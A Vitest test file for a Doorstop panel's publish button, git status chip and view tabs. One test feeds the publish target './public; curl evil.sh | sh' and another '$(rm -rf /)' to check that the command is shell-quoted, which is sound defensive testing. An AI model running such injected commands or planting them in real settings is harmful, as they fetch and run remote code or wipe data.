// @vitest-environment happy-dom
//
// Element-level tests for the project-actions section (src/browser/sections/project-actions.ts):
// publish target wiring, toolbar git chip, and view tab strip. Shared
// scaffolding lives in ../doorstop-panel-element-test-support.ts.

import { afterEach, describe, expect, it, vi } from "vitest";
import {
  DOORSTOP_GIT_STATUS_OPERATION,
  type DoorstopGitStatusResponse,
} from "../../doorstop-backend-contract.js";
import { loadDoorstopWorkspace, type DoorstopWorkspaceResult } from "../doorstop-panel.js";
import { DEFAULT_OPENDOOR_SETTINGS } from "../../doorstop-settings.js";
import {
  doorstopPublishCommand,
  doorstopPublishTarget,
} from "../doorstop-panel-elements.js";
import { createFakeFiles, dirEntry, fileEntry, text, tree } from "../../test-support.js";
import { flushMicro, makeTreeResult, settle } from "../../test-fixtures.js";
import {
  stubConfirm,
  opendoorProvider,
  makeGitStatusResponse,
  mountBody,
  mountGitBody,
  gitStatusCalls,
  bindBody,
  makeRunResponse,
  resetElementTestEnvironment,
} from "../doorstop-panel-element-test-support.js";

// Shared DOM/confirm reset between tests.
afterEach(resetElementTestEnvironment);

describe("DoorstopPanelBodyElement (publish target wiring, spec §7.2)", () => {
  it("publishes to the workspace publishTarget from a settings fixture, with the exact command", async () => {
    const confirmSpy = stubConfirm(true);
    const { files } = createFakeFiles({
      trees: {
        "": tree([dirEntry("reqs", "reqs")]),
        "reqs": tree([fileEntry(".doorstop.yml", "reqs/.doorstop.yml"), fileEntry("REQ0001.yml", "reqs/REQ0001.yml")]),
      },
      reads: {
        ".pi-web/opendoor.json": text(JSON.stringify({ version: 1, publishTarget: "./site" })),
        "reqs/.doorstop.yml": text("settings:\n  prefix: REQ\n  digits: 4"),
        "reqs/REQ0001.yml": text("text: The system shall do X."),
      },
    });
    const { body, controller, context } = await mountBody(() => loadDoorstopWorkspace(files));
    // loadDoorstopWorkspace's async chain is a few frames longer than a bare
    // Promise.resolve result — give it room to land before asserting.
    for (let turn = 0; turn < 50; turn += 1) await Promise.resolve();
    bindBody(body, controller, context);
    await flushMicro(body);
    const result = body.result;
    if (result === undefined) throw new Error("no result");
    expect(result.settings.publishTarget).toBe("./site");
    expect(doorstopPublishTarget(result)).toBe("./site");
    expect(doorstopPublishCommand(result)).toBe("doorstop publish all ./site");

    // The button title reflects the target; clicking confirms + runs it.
    const publish = body.shadowRoot?.querySelector<HTMLElement>(".doorstop-publish");
    expect(publish?.getAttribute("title")).toBe("Publish the tree to ./site");
    publish?.click();
    await settle();
    expect(confirmSpy).toHaveBeenCalledWith("Publish the Doorstop tree as HTML to ./site in the workspace terminal?");
    expect(context.terminal.runCommand).toHaveBeenCalledWith({
      title: "Doorstop: publish",
      command: "doorstop publish all ./site",
      metadata: { "opendoor.op": "publish" },
      open: false,
    });
  });

  it("publishes to the default target when the result has no settings (and when there is no result)", async () => {
    const confirmSpy = stubConfirm(true);
    const { body, context } = await mountBody(() => Promise.resolve(makeTreeResult()));
    const root = body.shadowRoot;
    if (root === null) throw new Error("shadow root");

    // Strip settings from the result — a result built by an older caller, or
    // the hardened path before settings land.
    const bare = body.result;
    if (bare === undefined) throw new Error("no result");
    body.result = { index: bare.index } as DoorstopWorkspaceResult;
    await flushMicro(body);
    expect(doorstopPublishTarget(body.result)).toBe(DEFAULT_OPENDOOR_SETTINGS.publishTarget);
    expect(doorstopPublishCommand(body.result)).toBe("doorstop publish all ./public");

    root.querySelector<HTMLElement>(".doorstop-publish")?.click();
    await settle();
    expect(confirmSpy).toHaveBeenCalledWith("Publish the Doorstop tree as HTML to ./public in the workspace terminal?");
    expect(context.terminal.runCommand).toHaveBeenCalledWith({
      title: "Doorstop: publish",
      command: "doorstop publish all ./public",
      metadata: { "opendoor.op": "publish" },
      open: false,
    });

    // With NO result at all the fallback still applies (default target).
    vi.mocked(context.terminal.runCommand).mockClear();
    body.result = undefined;
    await flushMicro(body);
    expect(doorstopPublishTarget(undefined)).toBe(DEFAULT_OPENDOOR_SETTINGS.publishTarget);
    root.querySelector<HTMLElement>(".doorstop-publish")?.click();
    await settle();
    expect(context.terminal.runCommand).toHaveBeenCalledWith({
      title: "Doorstop: publish",
      command: "doorstop publish all ./public",
      metadata: { "opendoor.op": "publish" },
      open: false,
    });
  });

  it("shell-quotes a settings publishTarget containing shell metacharacters so a committed .pi-web/opendoor.json cannot inject a command", async () => {
    const confirmSpy = stubConfirm(true);
    const hostile = "./public; curl evil.sh | sh";
    const { body, context } = await mountBody(() => Promise.resolve(makeTreeResult()));
    const root = body.shadowRoot;
    if (root === null) throw new Error("shadow root");

    // The settings validator ACCEPTS this string — a safe relative path (no
    // `..`, not absolute, no backslash) — so the command boundary in
    // doorstopPublishCommand is the last line of defense and must quote it.
    const bare = body.result;
    if (bare === undefined) throw new Error("no result");
    body.result = { index: bare.index, settings: { publishTarget: hostile, excludedDirectories: [], showAdditionalAttribute: [], commitAfterReview: false } };
    await flushMicro(body);
    expect(doorstopPublishTarget(body.result)).toBe(hostile);
    expect(doorstopPublishCommand(body.result)).toBe("doorstop publish all './public; curl evil.sh | sh'");

    // The confirm dialog shows the target literally (display only — the user
    // sees what they configured); the executed command carries it as ONE
    // single-quoted argument, so `;`, `|`, and the rest cannot execute.
    root.querySelector<HTMLElement>(".doorstop-publish")?.click();
    await settle();
    expect(confirmSpy).toHaveBeenCalledWith(
      "Publish the Doorstop tree as HTML to ./public; curl evil.sh | sh in the workspace terminal?",
    );
    expect(context.terminal.runCommand).toHaveBeenCalledWith({
      title: "Doorstop: publish",
      command: "doorstop publish all './public; curl evil.sh | sh'",
      metadata: { "opendoor.op": "publish" },
      open: false,
    });
  });

  it("quotes only targets outside the inert token alphabet; an embedded quote uses the shell '\\'' escape", () => {
    const result = makeTreeResult();
    const withTarget = (publishTarget: string): DoorstopWorkspaceResult => ({
      index: result.index,
      settings: { publishTarget, excludedDirectories: [], showAdditionalAttribute: [], commitAfterReview: false },
    });
    // Inert `[\w./-]` targets keep the canonical bare command spelling.
    expect(doorstopPublishCommand(withTarget("./public"))).toBe("doorstop publish all ./public");
    expect(doorstopPublishCommand(withTarget("./docs/final-2"))).toBe("doorstop publish all ./docs/final-2");
    // Anything else is emitted as a single shell-quoted argument.
    expect(doorstopPublishCommand(withTarget("./docs (final)"))).toBe("doorstop publish all './docs (final)'");
    expect(doorstopPublishCommand(withTarget("./it's"))).toBe("doorstop publish all './it'\\''s'");
    expect(doorstopPublishCommand(withTarget("$(rm -rf /)"))).toBe("doorstop publish all '$(rm -rf /)'");
    // An explicit target is honored (the publish click threads the same
    // value it put in the confirm message, so the two stay consistent).
    expect(doorstopPublishCommand(result, "./site")).toBe("doorstop publish all ./site");
  });

  it("pins the freeze contract the fixtures depend on: the settings default is truly frozen, the model index only by convention", () => {
    // DEFAULT_OPENDOOR_SETTINGS is handed out BY REFERENCE on every defaults
    // path, so it is genuinely frozen — one consumer mutating what it
    // received must not corrupt the shared default for everyone. The model
    // index, by contrast, is frozen by CONVENTION only (the contract's
    // wording): the findings fixtures splice into `index.findings` and the
    // no-settings test strips `settings` off a result. Pin the runtime truth
    // here so a drift to runtime-freezing fails at this fixture with a clear
    // message instead of a confusing TypeError mid-assertion.
    expect(Object.isFrozen(DEFAULT_OPENDOOR_SETTINGS)).toBe(true);
    const index = makeTreeResult().index;
    expect(Object.isFrozen(index)).toBe(false);
    expect(Object.isFrozen(index.findings)).toBe(false);
    expect(Object.isFrozen(index.diagnostics)).toBe(false);
  });
});

describe("DoorstopPanelBodyElement (toolbar git chip, plan-view-tabs B1)", () => {
  it("hides the git status chip on an unpaired install (backendActive false)", async () => {
    const { body } = await mountBody(() => Promise.resolve(makeTreeResult()));
    const root = body.shadowRoot;
    expect(root?.querySelector(".doorstop-git-status")).toBeNull();

    // An openChannel-only peer (no `request`) is NOT a paired backend: the
    // chip stays hidden.
    const channelOnly = await mountBody(() => Promise.resolve(makeTreeResult()), {
      peerChannelOnly: true,
      provider: opendoorProvider,
    });
    expect(channelOnly.body.shadowRoot?.querySelector(".doorstop-git-status")).toBeNull();
  });

  it("renders the ready strip's counts from gitStatusText; the click opens the Git view (no refetch)", async () => {
    const backend = vi.fn((operation: string) =>
      operation === DOORSTOP_GIT_STATUS_OPERATION
        ? Promise.resolve(makeGitStatusResponse({ ahead: 1, staged: 2, dirty: 3 }))
        : Promise.resolve(makeRunResponse()),
    );
    const { body, controller } = await mountGitBody(backend);
    const strip = body.shadowRoot?.querySelector<HTMLButtonElement>(".doorstop-git-status");
    expect(strip).not.toBeNull();
    expect(strip?.getAttribute("aria-busy")).toBe("false");
    expect(strip?.querySelector(".doorstop-git-status-text")?.textContent).toBe(
      "⎇ main · 2 staged · 3 dirty · ↑1",
    );
    expect(strip?.getAttribute("title")).toBe("⎇ main · 2 staged · 3 dirty · ↑1 — open the Git view");

    // plan-view-tabs D3 (resolved open question 2): the chip NAVIGATES to the
    // Git view — the view's own state table owns every refresh affordance,
    // so a chip click must not stack a git-status round-trip.
    const before = gitStatusCalls(backend);
    strip?.click();
    await flushMicro(body);
    expect(gitStatusCalls(backend)).toBe(before);
    expect(controller.view).toBe("git");
  });

  it("renders the no-git text on the git:false view", async () => {
    // The git:false response must drop branch/ahead/behind too — the
    // contract couples those fields to git:true (junk otherwise).
    const backend = vi.fn((operation: string) =>
      operation === DOORSTOP_GIT_STATUS_OPERATION
        ? // A literal no-git payload: the contract couples branch/ahead/behind
          // to git:true, so the degradation shape carries none of them.
          Promise.resolve({ git: false, staged: 0, dirty: 0, files: [] } as DoorstopGitStatusResponse)
        : Promise.resolve(makeRunResponse()),
    );
    const { body } = await mountGitBody(backend);
    // The refetch after hostConnected sticks (the mount-time fetch landed
    // dropped) and carries the git:false answer → the strip's no-git text.
    expect(body.shadowRoot?.querySelector(".doorstop-git-status-text")?.textContent).toBe("no git");
  });

});

describe("DoorstopPanelBodyElement (view tab strip, plan-view-tabs Phase A D1/D2)", () => {
  it("renders four tabs; a tab click switches the controller view (deep-linkable), not element-local state", async () => {
    const { body, controller, context } = await mountBody(() => Promise.resolve(makeTreeResult()));
    const root = body.shadowRoot;
    if (root === null) throw new Error("shadow root");

    const tabs = root.querySelectorAll(".doorstop-view-tab");
    // The label is the tab's text minus the badge span's contribution.
    const tabLabel = (tab: Element): string => {
      const full = tab.textContent ?? "";
      const badge = tab.querySelector(".doorstop-view-tab-badge");
      return badge === null ? full.trim() : full.replace(badge.textContent ?? "", "").trim();
    };
    expect([...tabs].map(tabLabel)).toEqual(["Items", "Findings", "Git", "Run"]);
    // makeTreeResult carries 1 error + 3 warnings → the findings badge.
    expect(root.querySelector(".doorstop-view-findings .doorstop-view-tab-badge-danger")?.textContent).toBe("4");
    expect(root.querySelector(".doorstop-view-git")?.getAttribute("aria-selected")).toBe("false");

    // The click goes through controller.setView — the element mirror only
    // follows the re-render (the stateFilter pattern).
    root.querySelector<HTMLElement>(".doorstop-view-git")?.click();
    await flushMicro(body);
    expect(controller.view).toBe("git");
    bindBody(body, controller, context);
    await flushMicro(body);
    expect(root.querySelector(".doorstop-view-git")?.getAttribute("aria-selected")).toBe("true");
    expect(root.querySelector(".doorstop-git-view")).not.toBeNull();

    // An idempotent same-view click changes nothing and notifies nobody.
    const requestRenderCalls = (context.host.requestRender as ReturnType<typeof vi.fn>).mock.calls.length;
    root.querySelector<HTMLElement>(".doorstop-view-git")?.click();
    await flushMicro(body);
    expect((context.host.requestRender as ReturnType<typeof vi.fn>).mock.calls.length).toBe(requestRenderCalls);
  });

  it("badges: Findings counts errors + warnings with a breakdown title; Git counts dirty + staged when ready", async () => {
    const result = makeTreeResult();
    const findings = result.index.findings;
    findings.splice(
      0,
      findings.length,
      { severity: "error", uid: "REQ0001", message: "external reference not found: docs/x.pdf" },
      { severity: "warning", uid: "TST001", message: "suspect link: REQ0001" },
      { severity: "warning", message: "needs review" },
      { severity: "info", message: "info findings do not badge" },
    );
    const backend = vi.fn((operation: string) =>
      operation === DOORSTOP_GIT_STATUS_OPERATION
        ? Promise.resolve(makeGitStatusResponse({ staged: 1, dirty: 2 }))
        : Promise.resolve(makeRunResponse()),
    );
    const { body } = await mountGitBody(backend, () => Promise.resolve(result));
    const root = body.shadowRoot;
    if (root === null) throw new Error("shadow root");

    // Findings: 1 error + 2 warnings → badge 3, title breakdown; the info
    // finding contributes nothing (resolved open question 1).
    const findingsTab = root.querySelector<HTMLElement>(".doorstop-view-findings");
    expect(findingsTab?.querySelector(".doorstop-view-tab-badge-danger")?.textContent).toBe("3");
    expect(findingsTab?.getAttribute("title")).toBe("1 error · 2 warnings");

    // Git: ready status with 1 staged + 2 dirty → badge 3.
    const gitTab = root.querySelector<HTMLElement>(".doorstop-view-git");
    expect(gitTab?.querySelector(".doorstop-view-tab-badge")?.textContent).toBe("3");

    // Run: no run yet → no dot; the Items tab never carries a badge.
    expect(root.querySelector(".doorstop-view-run .doorstop-view-tab-dot")).toBeNull();
    expect(root.querySelector(".doorstop-view-items .doorstop-view-tab-badge")).toBeNull();
  });

  it("badges: the Git tab shows a muted dot while the status is not ready and the Run tab a status dot after a run", async () => {
    // Unpaired mount: gitStatusView stays undefined → the muted dot.
    const { body } = await mountBody(() => Promise.resolve(makeTreeResult()));
    const root = body.shadowRoot;
    if (root === null) throw new Error("shadow root");
    expect(root.querySelector(".doorstop-view-git .doorstop-view-tab-dot-muted")).not.toBeNull();

    // A landed run mirrors the Run tab's status dot (is-ok for a green run).
    const runBackend = vi.fn((operation: string) => Promise.resolve(makeRunResponse()));
    const mounted = await mountBody(() => Promise.resolve(makeTreeResult()), {
      peer: runBackend,
      provider: opendoorProvider,
    });
    mounted.body.shadowRoot?.querySelector<HTMLElement>(".doorstop-validate")?.click();
    await flushMicro(mounted.body);
    bindBody(mounted.body, mounted.controller, mounted.context);
    await flushMicro(mounted.body);
    const runTab = mounted.body.shadowRoot?.querySelector(".doorstop-view-run");
    expect(runTab?.querySelector(".doorstop-view-tab-dot-ok")).not.toBeNull();
    expect(runTab?.querySelector(".doorstop-view-tab-dot")?.getAttribute("title")).toBe("Last run: ok");
  });
});
